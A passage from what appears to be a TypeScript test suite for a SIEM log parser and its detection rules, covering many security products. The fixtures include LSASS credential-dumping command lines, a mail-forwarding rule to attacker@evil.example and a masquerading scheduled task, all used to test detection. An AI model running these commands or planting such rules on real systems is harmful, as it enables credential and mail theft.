  const fmcQ: any = parseLogLine('firepower SFIMS: Protocol: TCP, SrcIP: 192.168.1.100, DstIP: 10.0.0.5, '
    + 'SrcPort: 45123, DstPort: 80, GID: 1, SID: 2100498, Message: "GPL ATTACK_RESPONSE id check returned root", '
    + 'InlineResult: Blocked');
  ok(/GPL ATTACK_RESPONSE id check returned root/.test(String(fmcQ?.message)),
    `3cp: the quoted SFIMS form still reads its signature (got ${fmcQ?.message})`);

  // Proofpoint TAP: the generic extended-syslog template — which reads a
  // severity, a msg, a src and a hostname, and nothing else — sat at dispatch
  // position 1141 while the purpose-built parser sat at 10638, so the generic
  // one won every race. A quarantined malware attachment scoring 100 arrived
  // as `info` with no sender, no recipient and the raw line as its message.
  const pp: any = parseLogLine(
    '<134>2026 Aug 24 09:35:00 pptap ProofpointTAP: messageID=abc@evil.example '
    + 'sender=attacker@evil.example recipient=finance@acme.com subject="Invoice overdue" '
    + 'threatType=attachment threatStatus=active classification=malware malwareScore=100 '
    + 'quarantineFolder=Blocked senderIP=203.0.113.77');
  ok(pp?.parserUsed === "proofpoint-tap-syslog",
    `3cp: the purpose-built TAP parser gets the record, not the four-field template (got ${pp?.parserUsed})`);
  ok(pp?.level === "error",
    `3cp: malware scored 100 and quarantined is not informational (got ${pp?.level})`);
  ok(pp?.user === "finance@acme.com" && pp?.fields?.sender === "attacker@evil.example",
    `3cp: who was targeted and who sent it (got ${pp?.user}/${pp?.fields?.sender})`);
  ok(pp?.sourceIp === "203.0.113.77",
    `3cp: senderIP is the relay to pivot a phishing wave on (got ${pp?.sourceIp})`);
  ok(pp?.fields?.riskScore === 100 && pp?.fields?.threatType === "malware",
    `3cp: Proofpoint's own verdict strength and class (got ${JSON.stringify(pp?.fields)})`);
  ok(pp?.action === "block",
    `3cp: a quarantined message was stopped (got ${pp?.action})`);
  // A Proofpoint line WITHOUT the TAP field vocabulary must still reach the
  // generic template — the deferral is scoped, not a removal.
  const ppGeneric: any = parseLogLine(
    "<134>2026 Aug 24 09:36:00 pptap proofpoint: campaign update msg=\"campaign 44 refreshed\" severity=low");
  ok(ppGeneric?.parserUsed === "parseProofpointTapExtSyslog",
    `3cp: a non-TAP Proofpoint line still reaches the extended template (got ${ppGeneric?.parserUsed})`);

  // GCP SCC computed the resource and then used it only to mine a project id,
  // so a finding named the problem and never the instance it was on — nothing
  // to assign, deduplicate against the next scan, or check as fixed.
  const scc: any = parseLogLine(JSON.stringify({ finding: {
      name: "organizations/1/sources/2/findings/f1", parent: "organizations/1/sources/2",
      resourceName: "//compute.googleapis.com/projects/acme-prod/zones/us-central1-a/instances/bastion",
      state: "ACTIVE", category: "OPEN_FIREWALL", severity: "HIGH",
      eventTime: "2026-08-24T09:25:00Z" },
    resource: { projectDisplayName: "acme-prod" } }));
  ok(scc?.parserUsed === "gcp-scc-json",
    `3cp: the SCC finding routes to its own parser (got ${scc?.parserUsed})`);
  ok(scc?.fields?.targetObject === "//compute.googleapis.com/projects/acme-prod/zones/us-central1-a/instances/bastion",
    `3cp: WHICH instance the firewall is open on (got ${scc?.fields?.targetObject})`);
  ok(/instances\/bastion/.test(String(scc?.message)),
    `3cp: the resource reaches the message too (got ${scc?.message})`);
  ok(scc?.fields?.findingType === "OPEN_FIREWALL" && scc?.fields?.vendorSeverity === "HIGH"
     && scc?.fields?.detectionId === "f1",
    `3cp: finding class, severity and id are columns (got ${JSON.stringify(scc?.fields)})`);
}

// ── 3cq. A rule that could not match the source it was written for ──────────
{
  // Same helper as 3cd: the REAL rule text run against the REAL parsed
  // message, so "the rule fires" means the shipped regex matched, not that a
  // copy of it did.
  const byName = new Map((OUT_OF_BOX_RULES as any[]).map((r: any) => [r?.name, r]));
  const firesOn = (ruleName: string, message: string): boolean | string => {
    const rule = byName.get(ruleName);
    if (!rule) return `rule "${ruleName}" is not in the library`;
    // Honour `not_regex` too. Filtering to `operator === "regex"` treated a
    // rule's EXCLUSIONS as if they were absent, so this helper reported a rule
    // as firing on a message its own guard blocks — the same blindness the
    // noise script carried until it was corrected.
    const conds = (rule.conditions ?? []).filter(
      (c: any) => c?.field === "message" && typeof c?.value === "string"
        && (c?.operator === "regex" || c?.operator === "not_regex"));
    if (!conds.some((c: any) => c.operator === "regex")) return `rule "${ruleName}" has no message regex`;
    for (const c of conds) {
      const body = c.value.startsWith("(?i)") ? c.value.slice(4) : c.value;
      const flags = c.value.startsWith("(?i)") ? "i" : "";
      let re: RegExp;
      try { re = new RegExp(body, flags); } catch (e: any) { return `bad regex: ${e?.message}`; }
      const hit = re.test(message);
      if (c.operator === "regex" ? !hit : hit) return false;
    }
    return true;
  };

  // Entra ID Protection renamed Microsoft's own field names when composing its
  // message — `riskEventType` became a bracket, `riskState` became `state=`,
  // `riskDetail` became `detail=` — and the shipped rules for this source
  // match Microsoft's spellings. Three were dark against the parser feeding
  // them, one of them named "Azure AD Risky Sign-In", which exists for nothing
  // else. A rule that cannot match its own source is worse than a missing
  // rule: the coverage is on the board and the detection is not.
  const entra: any = parseLogLine(JSON.stringify({ id: "rd-1",
    riskEventType: "unfamiliarFeatures", riskType: "unfamiliarFeatures",
    riskState: "atRisk", riskLevel: "high", riskDetail: "none", activity: "signin",
    detectedDateTime: "2026-08-25T08:00:01Z", ipAddress: "185.220.101.44",
    location: { city: "Moscow", countryOrRegion: "RU" },
    userPrincipalName: "dana@acme.com", userId: "u-1" }));
  ok(entra?.parserUsed === "azure-ad-identity-protection",
    `3cq: the risk detection routes to its own parser (got ${entra?.parserUsed})`);
  ok(/riskEventType=unfamiliarFeatures/.test(String(entra?.message))
     && /riskState=atRisk/.test(String(entra?.message)),
    `3cq: the message uses Microsoft's own field names (got ${entra?.message})`);
  ok(firesOn("Azure AD Risky Sign-In", String(entra?.message)) === true,
    `3cq: the rule written for this source fires on this source (msg=${entra?.message})`);
  ok(firesOn("Login Velocity Too High for Physical Travel", String(entra?.message)) === true,
    `3cq: the travel rule reads riskEventType too (msg=${entra?.message})`);
  // Identity Protection DETECTS; Conditional Access is what allows or blocks,
  // and that is a different record. A risk event type is not a verdict.
  ok(!entra?.action || /^(?:allow|block)$/.test(String(entra.action)),
    `3cq: a risk event type is not a verdict (got ${entra?.action})`);
  // `atRisk` is a risk STATE, so it is in `findingState` rather than `outcome`.
  ok(entra?.fields?.findingType === "unfamiliarFeatures" && entra?.fields?.findingState === "atRisk",
    `3cq: the risk type and state are columns (got ${JSON.stringify(entra?.fields)})`);
  ok(!/=\?/.test(String(entra?.message)),
    `3cq: no "?" fillers stand in for absent fields (got ${entra?.message})`);
  // The rule must stay quiet on a record Microsoft did NOT flag.
  const entraOk: any = parseLogLine(JSON.stringify({ id: "rd-2",
    riskEventType: "none", riskState: "none", riskLevel: "none",
    detectedDateTime: "2026-08-25T08:05:00Z", ipAddress: "10.4.2.2",
    userPrincipalName: "dana@acme.com" }));
  ok(firesOn("Azure AD Risky Sign-In", String(entraOk?.message)) === false,
    `3cq: a sign-in Microsoft did not flag does not fire it (msg=${entraOk?.message})`);

  // CyberArk had FOUR parsers competing, and the thinnest ran first: a
  // contractor retrieving a production database password — the single most
  // consequential record a PAM system emits — arrived at `info` with the raw
  // line as its message, no target account and no result.
  const ca: any = parseLogLine('2026 Aug 25 08:10:00 cyberark CyberArk: Safe=PROD-DB '
    + 'Activity="Retrieve password" Requester=contractor@acme.com TargetAccount=oracle_sys '
    + 'Address=db-prod-01.acme.local Reason="emergency access" Result=Success');
  ok(ca?.parserUsed === "cyberark-pas",
    `3cq: the EPV record reaches the parser that reads it (got ${ca?.parserUsed})`);
  ok(ca?.user === "contractor@acme.com" && ca?.fields?.targetUser === "oracle_sys",
    `3cq: who asked and whose credential it was are different principals (got ${ca?.user}/${ca?.fields?.targetUser})`);
  ok(ca?.fields?.operation === "Retrieve password",
    `3cq: the quoted activity is not truncated at its first word (got ${ca?.fields?.operation})`);
  ok(ca?.fields?.policyName === "PROD-DB" && ca?.fields?.targetObject === "db-prod-01.acme.local",
    `3cq: the Safe and the machine reached for (got ${JSON.stringify(ca?.fields)})`);
  ok(ca?.level === "warn" && ca?.fields?.outcome === "success",
    `3cq: a successful privileged retrieval is not routine (got ${ca?.level}/${ca?.fields?.outcome})`);
  // A denied request is an access-control failure and must differ.
  const caDeny: any = parseLogLine('2026 Aug 25 08:11:00 cyberark CyberArk: Safe=PROD-DB '
    + 'Activity="Retrieve password" Requester=contractor@acme.com TargetAccount=oracle_sys '
    + 'Result=Failure Reason="Not authorised"');
  // `deny` is canonicalised to `block` downstream; what matters is that it
  // differs from the successful retrieval above, which renders `allow`.
  ok(caDeny?.action === "block" && caDeny?.fields?.outcome === "failure"
     && caDeny?.action !== ca?.action,
    `3cq: a refused retrieval reads differently from a granted one (got ${caDeny?.action}/${caDeny?.fields?.outcome} vs ${ca?.action})`);
  // The OTHER CyberArk dialect keeps its own parser, and stops printing empty
  // assignments for fields the record never stated.
  const caLower: any = parseLogLine('2026 Aug 25 08:41:00 vault01 cyberark: vault=EPV1 '
    + 'safe=UNIX-ROOT account=root user=alice activity="Retrieve password"');
  ok(caLower?.parserUsed === "parseCyberArkSyslog",
    `3cq: the lower-case dialect still has its own parser (got ${caLower?.parserUsed})`);
  ok(!/\w+=(?:\s|$)/.test(String(caLower?.message)),
    `3cq: no empty assignments for fields the record did not state (got ${caLower?.message})`);
  ok(caLower?.fields?.operation === "Retrieve password",
    `3cq: a quoted activity survives there too (got ${caLower?.fields?.operation})`);

  // Cortex XDR printed `user=?` beside a record that stated the user, because
  // `user_name` was not in the chain; and it never read the vendor's own
  // BLOCKED/DETECTED verdict, so a prevented execution was indistinguishable
  // from one that ran.
  const cx: any = parseLogLine(JSON.stringify({ alert_id: "cx-51",
    name: "Behavioral Threat Detected", severity: "high", category: "Malware",
    action: "BLOCKED", host_name: "SRV-APP-03", user_name: "acme\\svc_iis",
    local_ip: "10.4.3.3", remote_ip: "203.0.113.150",
    detection_timestamp: 1787654400000, mitre_tactic_id_and_name: ["TA0002 - Execution"] }));
  ok(cx?.user === "svc_iis" && cx?.fields?.userDomain === "acme" && !/user=\?/.test(String(cx?.message)),
    `3cq: the account the blocked process ran as (got ${cx?.user})`);
  ok(cx?.action === "block",
    `3cq: Cortex says whether it blocked or only watched (got ${cx?.action})`);
  ok(cx?.destinationIp === "203.0.113.150",
    `3cq: the far end of the connection (got ${cx?.destinationIp})`);
  ok(cx?.fields?.detectionId === "cx-51" && cx?.fields?.mitreTactic === "TA0002",
    `3cq: alert id and tactic are columns (got ${JSON.stringify(cx?.fields)})`);
  ok(!/=\?/.test(String(cx?.message)),
    `3cq: Cortex prints no "?" fillers either (got ${cx?.message})`);

  // Defender's ALERTS api nests the account under RelatedUser and capitalises
  // ComputerDnsName; neither spelling was matched, so a credential-dumping
  // alert had no user AND no machine — nothing to assign it to.
  const df: any = parseLogLine(JSON.stringify({ AlertId: "da-991",
    Title: "Suspicious credential dumping via LSASS access", Category: "CredentialAccess",
    Severity: "High", Status: "New", DetectionSource: "WindowsDefenderAtp",
    MachineId: "m-77", ComputerDnsName: "WKS-22.acme.local",
    AlertCreationTime: "2026-08-25T08:20:00Z",
    RelatedUser: { userName: "jdoe", domainName: "CORP" } }));
  ok(df?.user === "jdoe" && df?.fields?.userDomain === "CORP",
    `3cq: the account the alert is about (got ${df?.user})`);
  ok(df?.hostname === "WKS-22.acme.local",
    `3cq: the machine it happened on (got ${df?.hostname})`);
  ok(df?.fields?.detectionId === "da-991" && df?.fields?.findingType === "CredentialAccess",
    `3cq: alert id and category are columns (got ${JSON.stringify(df?.fields)})`);
}

// ── 3cr. The command line, on the flagship EDR ─────────────────────────────
// This repo already fixed exactly this defect for Microsoft Defender, and left
// it in place on CrowdStrike: the command line — the single most valuable EDR
// field, and the one nearly every process-execution rule matches on — sat in
// `fields.commandLine` while detection rules resolve `message`. Measured
// against the shipped library, three credential-dumping rules were DARK on
// Falcon detections whose command line names the technique outright, among
// them "LSASS Memory Dump via Comsvcs.dll", which exists for that and nothing
// else. Found by sweeping every realistic corpus record for rules that match
// the RAW line but not the PARSED message.
{
  const byName = new Map((OUT_OF_BOX_RULES as any[]).map((r: any) => [r?.name, r]));
  const firesOn = (ruleName: string, message: string): boolean | string => {
    const rule = byName.get(ruleName);
    if (!rule) return `rule "${ruleName}" is not in the library`;
    // Honour `not_regex` too. Filtering to `operator === "regex"` treated a
    // rule's EXCLUSIONS as if they were absent, so this helper reported a rule
    // as firing on a message its own guard blocks — the same blindness the
    // noise script carried until it was corrected.
    const conds = (rule.conditions ?? []).filter(
      (c: any) => c?.field === "message" && typeof c?.value === "string"
        && (c?.operator === "regex" || c?.operator === "not_regex"));
    if (!conds.some((c: any) => c.operator === "regex")) return `rule "${ruleName}" has no message regex`;
    for (const c of conds) {
      const body = c.value.startsWith("(?i)") ? c.value.slice(4) : c.value;
      let re: RegExp;
      try { re = new RegExp(body, c.value.startsWith("(?i)") ? "i" : ""); }
      catch (e: any) { return `bad regex: ${e?.message}`; }
      const hit = re.test(message);
      if (c.operator === "regex" ? !hit : hit) return false;
    }
    return true;
  };

  // Falcon Streaming DetectionSummaryEvent: rundll32 driving comsvcs.dll
  // MiniDump against LSASS — the textbook living-off-the-land credential dump.
  const falcon: any = parseLogLine(JSON.stringify({
    metadata: { eventType: "DetectionSummaryEvent", eventCreationTime: 1787654400000 },
    event: { DetectName: "Credential Theft via LSASS Access",
      DetectDescription: "A process accessed LSASS memory",
      ComputerName: "WKS-ENG-21", UserName: "corp\\mchen",
      FileName: "rundll32.exe", ParentBaseFileName: "cmd.exe",
      CommandLine: "rundll32.exe comsvcs.dll MiniDump 704 C:\\temp\\out.dmp full",
      SeverityName: "High", Severity: 4, Tactic: "Credential Access",
      Technique: "OS Credential Dumping" } }));
  ok(/cmd="rundll32\.exe comsvcs\.dll MiniDump/.test(String(falcon?.message)),
    `3cr: the command line is in the searchable text, not only a field (got ${falcon?.message})`);
  ok(falcon?.fields?.commandLine === "rundll32.exe comsvcs.dll MiniDump 704 C:\\temp\\out.dmp full",
    `3cr: and still a typed column (got ${falcon?.fields?.commandLine})`);
  for (const rule of ["Credential Dumping Tool Detected", "LSASS Memory Dump via Comsvcs.dll",
                      "LSASS Process Memory Accessed"]) {
    ok(firesOn(rule, String(falcon?.message)) === true,
      `3cr: "${rule}" fires on a Falcon detection that names the technique (msg=${falcon?.message})`);
  }
  // The flattened branch carried only the detection NAME; the tool name lived
  // in the command line and never reached the text.
  const flat: any = parseLogLine(JSON.stringify({
    metadata: { eventType: "DetectionSummaryEvent", eventCreationTime: 1787654400000 },
    DetectName: "Credential Access via OS Credential Dumping", SeverityName: "High",
    Severity: 4, ComputerName: "WKS-14", UserName: "amcguire",
    FileName: "procdump64.exe",
    CommandLine: "procdump64.exe -ma lsass.exe out.dmp" }));
  ok(/procdump64\.exe -ma lsass\.exe/.test(String(flat?.message)),
    `3cr: the flattened branch carries the command line too (got ${flat?.message})`);
  ok(firesOn("Credential Dumping Tool Detected", String(flat?.message)) === true,
    `3cr: the tool the record names is the tool the rule matches (msg=${flat?.message})`);

  // Empty assignments: an audit event has no file and no disposition, and said
  // so with `file="" disposition=""` — blank rather than absent.
  const audit: any = parseLogLine(JSON.stringify({
    metadata: { eventType: "AuthActivityAuditEvent", eventCreationTime: 1787654400000 },
    event: { OperationName: "twoFactorAuthenticate", ServiceName: "CrowdStrike Authentication",
      Success: true, UserId: "amcguire@acme.example", Severity: 1 } }));
  ok(!/=""/.test(String(audit?.message)) && !/\w+=(?:\s|$)/.test(String(audit?.message)),
    `3cr: no empty assignments on a record that stated no file (got ${audit?.message})`);
  ok(/user=amcguire@acme\.example/.test(String(audit?.message)),
    `3cr: the principal the audit event names (got ${audit?.message})`);

  // LogScale: a NetworkConnectIP4 record has no file, no parent and no user,
  // and rendered three `?` fillers for them.
  const ls: any = parseLogLine(JSON.stringify({ event_simpleName: "NetworkConnectIP4",
    Timestamp: 1787654400000, ComputerName: "WEB-SRV-07", aid: "a1", aip: "10.4.1.7",
    RemoteAddressIP4: "203.0.113.9", RemotePort: "443" }));
  ok(!/=\?/.test(String(ls?.message)),
    `3cr: absent fields are absent, not "?" (got ${ls?.message})`);
  ok(/host=WEB-SRV-07/.test(String(ls?.message)),
    `3cr: the host it did state survives (got ${ls?.message})`);
}

// ── 3cs. A truncated hash is not a hash ────────────────────────────────────
// Four parsers rendered the SHA-256 as a stub — 8, 12, 12 and 16 characters,
// two of them with a trailing "..." to look deliberate. A partial digest
// matches no IOC list, no threat-intel lookup and no rule ("Known Malware Hash
// Executed" requires [a-f0-9]{32,64}), and it is worse than an absent one
// because it reads as present. On the two Sophos parsers it was destroying the
// indicator outright: `extractHashIocs` works off the rendered text, so a
// ransomware detection carrying a full digest published NO file hash at all.
{
  const H = "7f83b1657ff1fc53b92dc18148a1d65dfc2d4b1fa3d677284addd200126d9069";
  const sophosSys: any = parseLogLine(
    `2026 Aug 26 10:00:00 sophos: type=ransomware name="Mal/Generic-S" device=SRV-DB-02 `
    + `file=C:\\tmp\\evil.exe action=blocked user=corp\\sam sha256=${H}`);
  ok(sophosSys?.parserUsed === "parseSophosInterceptXSyslog",
    `3cs: the Sophos syslog record routes to its parser (got ${sophosSys?.parserUsed})`);
  ok(String(sophosSys?.message).includes(H),
    `3cs: the whole digest, not a stub (got ${sophosSys?.message})`);
  ok(Array.isArray(sophosSys?.iocs) && sophosSys.iocs.includes(`sha256:${H}`),
    `3cs: a ransomware detection publishes its file hash as an indicator (got ${JSON.stringify(sophosSys?.iocs)})`);

  const sophosJson: any = parseLogLine(JSON.stringify({ sophos: true, type: "ransomware",
    name: "Mal/Generic-S", device: "SRV-DB-02", action: "blocked", sha256: H,
    when: "2026-08-26T10:00:00Z" }));
  ok(String(sophosJson?.message).includes(H)
     && Array.isArray(sophosJson?.iocs) && sophosJson.iocs.includes(`sha256:${H}`),
    `3cs: the JSON sibling too (got ${sophosJson?.message} / ${JSON.stringify(sophosJson?.iocs)})`);
  // …and it stops printing fields the record never stated.
  ok(!/\w+=(?:\s|$)/.test(String(sophosJson?.message)),
    `3cs: no empty assignments (got ${sophosJson?.message})`);

  // Trellix ATD rendered `sha256=<16 chars>...`, so the sample's SHA-256 never
  // became an indicator at all — only its MD5 did.
  const atd: any = parseLogLine(JSON.stringify({ Summary: { JobId: 88213, TaskId: 154902,
    MalwareName: "GenericRXAA-AA!9C1B0FF6F0A9",
    Subject: { Name: "invoice_08082026.exe", Type: "PE32 executable",
      md5: "9c1b0ff6f0a97e5a4c2b3d4e5f60718a", sha256: H },
    Verdict: { Severity: "5", Description: "Malicious" } } }));
  ok(String(atd?.message).includes(H) && !/\.\.\./.test(String(atd?.message)),
    `3cs: Trellix publishes the whole digest (got ${atd?.message})`);
  ok(Array.isArray(atd?.iocs) && atd.iocs.includes(`sha256:${H}`),
    `3cs: and it reaches the indicator list (got ${JSON.stringify(atd?.iocs)})`);
  // The MD5 it always had must survive alongside it.
  ok(atd?.iocs?.includes("md5:9c1b0ff6f0a97e5a4c2b3d4e5f60718a"),
    `3cs: the MD5 is not displaced by the SHA-256 (got ${JSON.stringify(atd?.iocs)})`);
  // A record with no digest must not gain a `sha256=` with nothing after it.
  const atdNoHash: any = parseLogLine(JSON.stringify({ Summary: { JobId: 1, TaskId: 2,
    Subject: { Name: "doc.pdf", Type: "PDF" }, Verdict: { Severity: "1", Description: "Clean" } } }));
  ok(!/sha256=(?:\s|$)/.test(String(atdNoHash?.message))
     && !/md5=\?/.test(String(atdNoHash?.message)),
    `3cs: no empty or "?" digest on a record that carried none (got ${atdNoHash?.message})`);

  // Santa's whole record is "this binary ran or was denied, here is its
  // digest", and the digest was not in the message at all.
  const santa: any = parseLogLine(
    `[2026-08-26T10:00:00.000Z] I santad: action=EXEC|decision=DENY|reason=BINARY|`
    + `explain=blocked by rule|sha256=${H}|path=/Users/Shared/.update_helper|args=-silent|uid=502`);
  ok(String(santa?.message).includes(H),
    `3cs: Santa names the binary it denied (got ${santa?.message})`);

  // ── The mailbox rule that said nothing about itself ──────────────────────
  // A Unified Audit Log New-InboxRule rendered as "New-InboxRule by
  // jdoe@example.com": a rule was created, and nothing about what it does.
  // `Parameters[]` is the whole substance — here `DeleteMessage=True` and
  // `SubjectContainsWords=invoice;payment`, a rule that silently deletes
  // anything mentioning invoices or payments, which is the textbook
  // business-email-compromise persistence step. ForwardTo and RedirectTo, the
  // exfiltration destinations, live in the same array.
  const rule: any = parseLogLine(JSON.stringify({ CreationTime: "2026-07-21T09:40:12",
    Id: "d4e5f6a7", Operation: "New-InboxRule", RecordType: 1, ResultStatus: "True",
    Workload: "Exchange", UserId: "jdoe@example.com", ClientIP: "185.220.101.44",
    Parameters: [{ Name: "DeleteMessage", Value: "True" },
                 { Name: "SubjectContainsWords", Value: "invoice;payment" }] }));
  ok(rule?.parserUsed === "office365",
    `3cs: the audit record routes to the Office 365 parser (got ${rule?.parserUsed})`);
  ok(/DeleteMessage=True/.test(String(rule?.message))
     && /SubjectContainsWords=invoice;payment/.test(String(rule?.message)),
    `3cs: what the mailbox rule actually does (got ${rule?.message})`);
  ok(rule?.user === "jdoe@example.com" && rule?.sourceIp === "185.220.101.44",
    `3cs: who created it and from where (got ${rule?.user}/${rule?.sourceIp})`);
  // A forwarding rule names its destination, and that must survive too.
  const fwd: any = parseLogLine(JSON.stringify({ CreationTime: "2026-07-21T09:41:00",
    Operation: "New-InboxRule", RecordType: 1, ResultStatus: "True", Workload: "Exchange",
    UserId: "jdoe@example.com",
    Parameters: [{ Name: "ForwardTo", Value: "attacker@evil.example" }] }));
  ok(/ForwardTo=attacker@evil\.example/.test(String(fwd?.message)),
    `3cs: the forwarding destination is in the record (got ${fwd?.message})`);
  // An operation with no parameters must not gain trailing noise.
  const plain: any = parseLogLine(JSON.stringify({ CreationTime: "2026-07-21T09:42:00",
    Operation: "MailboxLogin", RecordType: 2, ResultStatus: "True", Workload: "Exchange",
    UserId: "jdoe@example.com" }));
  ok(String(plain?.message).trim() === "MailboxLogin by jdoe@example.com",
    `3cs: a parameterless operation is unchanged (got ${plain?.message})`);
}

// ── 3ct. The task name is the lie; the command is the truth ────────────────
{
  const byName = new Map((OUT_OF_BOX_RULES as any[]).map((r: any) => [r?.name, r]));
  const firesOn = (ruleName: string, message: string): boolean | string => {
    const rule = byName.get(ruleName);
    if (!rule) return `rule "${ruleName}" is not in the library`;
    // Honour `not_regex` too. Filtering to `operator === "regex"` treated a
    // rule's EXCLUSIONS as if they were absent, so this helper reported a rule
    // as firing on a message its own guard blocks — the same blindness the
    // noise script carried until it was corrected.
    const conds = (rule.conditions ?? []).filter(
      (c: any) => c?.field === "message" && typeof c?.value === "string"
        && (c?.operator === "regex" || c?.operator === "not_regex"));
    if (!conds.some((c: any) => c.operator === "regex")) return `rule "${ruleName}" has no message regex`;
    for (const c of conds) {
      const body = c.value.startsWith("(?i)") ? c.value.slice(4) : c.value;
      let re: RegExp;
      try { re = new RegExp(body, c.value.startsWith("(?i)") ? "i" : ""); }
      catch (e: any) { return `bad regex: ${e?.message}`; }
      const hit = re.test(message);
      if (c.operator === "regex" ? !hit : hit) return false;
    }
    return true;
  };

  // A 4698 rendered the task NAME and dropped `TaskContent`, which the parser
  // read for its own suspicion test and then threw away. On a persistence
  // event the name is the attacker's choice — made to look like Microsoft's
  // own — and the Command is what actually runs. Here the name is
  // `\Microsoft\Windows\UpdateOrchestrator\SysHelper` and the command is
  // `C:\Users\Public\svchost.exe -w hidden`: a fake svchost in a
  // world-writable directory, launched hidden at logon. Every rule matching a
  // masquerading binary was reading the lie and never the truth.
  const task: any = parseLogLine(JSON.stringify({ EventID: 4698, Channel: "Security",
    TimeCreated: "2026-08-07T15:52:41.1234567Z", Computer: "DC-01.acme.local",
    SubjectUserName: "svc_deploy", SubjectDomainName: "CORP",
    TaskName: "\\Microsoft\\Windows\\UpdateOrchestrator\\SysHelper",
    TaskContent: '<?xml version="1.0" encoding="UTF-16"?><Task version="1.4">'
      + "<Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>"
      + '<Actions Context="Author"><Exec><Command>C:\\Users\\Public\\svchost.exe</Command>'
      + "<Arguments>-w hidden</Arguments></Exec></Actions></Task>" }));
  ok(task?.parserUsed === "windows-scheduled-task",
    `3ct: the 4698 routes to the scheduled-task parser (got ${task?.parserUsed})`);
  ok(/C:\\Users\\Public\\svchost\.exe -w hidden/.test(String(task?.message)),
    `3ct: what the task actually runs (got ${task?.message})`);
  ok(task?.fields?.commandLine === "C:\\Users\\Public\\svchost.exe -w hidden"
     && task?.fields?.fileName === "svchost.exe",
    `3ct: the command and the binary are columns (got ${JSON.stringify(task?.fields)})`);
  ok(task?.fields?.triggerType === "LogonTrigger",
    `3ct: persistence at logon is stated (got ${task?.fields?.triggerType})`);
  ok(task?.level === "error" && task?.user === "svc_deploy",
    `3ct: a task under \\Public is not routine, and names who made it (got ${task?.level}/${task?.user})`);
  ok(firesOn("Process Masquerading as System Process", String(task?.message)) === true,
    `3ct: the masquerading rule sees the fake svchost (msg=${task?.message})`);
  // A task with no TaskContent must not gain an empty command.
  const bare: any = parseLogLine(JSON.stringify({ EventID: 4699, Channel: "Security",
    Computer: "DC-01", SubjectUserName: "admin", TaskName: "\\Acme\\Cleanup" }));
  ok(!/command=/.test(String(bare?.message)) && !/trigger=/.test(String(bare?.message)),
    `3ct: no command on a record that carried no definition (got ${bare?.message})`);

  // Suricata: the message was the signature alone. `alert.category` is
  // Suricata's own classification of what the signature MEANS, and
  // `alert.action` is the harsher fact — on a C2 beacon, "allowed" means the
  // sensor was not inline and the beacon went through.
  const c2: any = parseLogLine(JSON.stringify({ timestamp: "2026-08-09T14:22:31.847382+0000",
    event_type: "alert", src_ip: "10.44.2.117", src_port: 51820, dest_ip: "203.0.113.45",
    dest_port: 443, proto: "TCP", app_proto: "tls", in_iface: "ens5",
    alert: { action: "allowed", gid: 1, signature_id: 2027863, rev: 4,
      signature: "ET MALWARE Cobalt Strike Beacon Observed",
      category: "Malware Command and Control Activity Detected", severity: 1 } }));
  ok(/category="Malware Command and Control Activity Detected"/.test(String(c2?.message)),
    `3ct: Suricata's own classtype is in the text (got ${c2?.message})`);
  ok(/action=allowed/.test(String(c2?.message)),
    `3ct: the beacon was ALLOWED through, and the text says so (got ${c2?.message})`);
  ok(firesOn("Connection to Known Malware C2 Infrastructure", String(c2?.message)) === true,
    `3ct: the C2 rule matches the classtype (msg=${c2?.message})`);
  ok(c2?.sourceIp === "10.44.2.117" && c2?.destinationIp === "203.0.113.45",
    `3ct: both ends survive (got ${c2?.sourceIp} → ${c2?.destinationIp})`);
  // A non-alert EVE record has no signature and must keep its own summary.
  const dns: any = parseLogLine(JSON.stringify({ timestamp: "2026-08-09T14:23:00.000000+0000",
    event_type: "dns", src_ip: "10.44.2.117", dest_ip: "10.44.0.2", proto: "UDP",
    dns: { type: "query", rrname: "evil.example", rrtype: "A" } }));
  ok(!/category="/.test(String(dns?.message)) && String(dns?.message).length > 0,
    `3ct: a non-alert record keeps its own summary (got ${dns?.message})`);

  // kube-score reported COUNTS and named nothing — "critical=1 warnings=1"
  // says a deployment failed a check without saying which, so the finding
  // cannot be triaged or assigned.
  const ks: any = parseLogLine(JSON.stringify({ object_name: "apps/v1/Deployment/payments-api",
    type_meta: { kind: "Deployment", apiVersion: "apps/v1" },
    object_meta: { name: "payments-api", namespace: "prod-payments" },
    checks: [{ check: { name: "Container Security Context User Group ID",
        id: "container-security-context-user-group-id", target_type: "Pod" }, grade: 1,
        comments: [{ path: "payments-api", summary: "The container is running with a low user ID" }] },
      { check: { name: "Container Resources", id: "container-resources", target_type: "Pod" },
        grade: 5, comments: [] }] }));
  ok(/Container Security Context User Group ID/.test(String(ks?.message)),
    `3ct: the failing check is named (got ${ks?.message})`);
  ok(/running with a low user ID/.test(String(ks?.message)),
    `3ct: and its remediation summary comes with it (got ${ks?.message})`);
  ok(ks?.fields?.namespace === "prod-payments"
     && ks?.fields?.findingType === "container-security-context-user-group-id",
    `3ct: namespace and check id are columns (got ${JSON.stringify(ks?.fields)})`);
  // kube-score is a static analyser: it grades a manifest and admits nothing.
  ok(!ks?.action,
    `3ct: a static analyser renders no admission verdict (got ${ks?.action})`);
}

// ── 3cu. A scan reports a SET of findings, not its first one ───────────────
{
  const byName = new Map((OUT_OF_BOX_RULES as any[]).map((r: any) => [r?.name, r]));
  const firesOn = (ruleName: string, message: string): boolean | string => {
    const rule = byName.get(ruleName);
    if (!rule) return `rule "${ruleName}" is not in the library`;
    // Honour `not_regex` too. Filtering to `operator === "regex"` treated a
    // rule's EXCLUSIONS as if they were absent, so this helper reported a rule
    // as firing on a message its own guard blocks — the same blindness the
    // noise script carried until it was corrected.
    const conds = (rule.conditions ?? []).filter(
      (c: any) => c?.field === "message" && typeof c?.value === "string"
        && (c?.operator === "regex" || c?.operator === "not_regex"));
    if (!conds.some((c: any) => c.operator === "regex")) return `rule "${ruleName}" has no message regex`;
    for (const c of conds) {
      const body = c.value.startsWith("(?i)") ? c.value.slice(4) : c.value;
      let re: RegExp;
      try { re = new RegExp(body, c.value.startsWith("(?i)") ? "i" : ""); }
      catch (e: any) { return `bad regex: ${e?.message}`; }
      const hit = re.test(message);
      if (c.operator === "regex" ? !hit : hit) return false;
    }
    return true;
  };

  // Terrascan published only its TOP violation and a count of the rest, so
  // every other finding in the same scan was invisible. Here the dropped one
  // is `unrestrictedIngressAccess` — SSH open from 0.0.0.0/0 on the bastion —
  // the more exploitable of the two, below the fold because its severity
  // happened to sort second.
  const ts: any = parseLogLine(JSON.stringify({ results: { violations: [
      { rule_name: "s3EnforceUserACL", description: "S3 bucket Access is Public Read ACL",
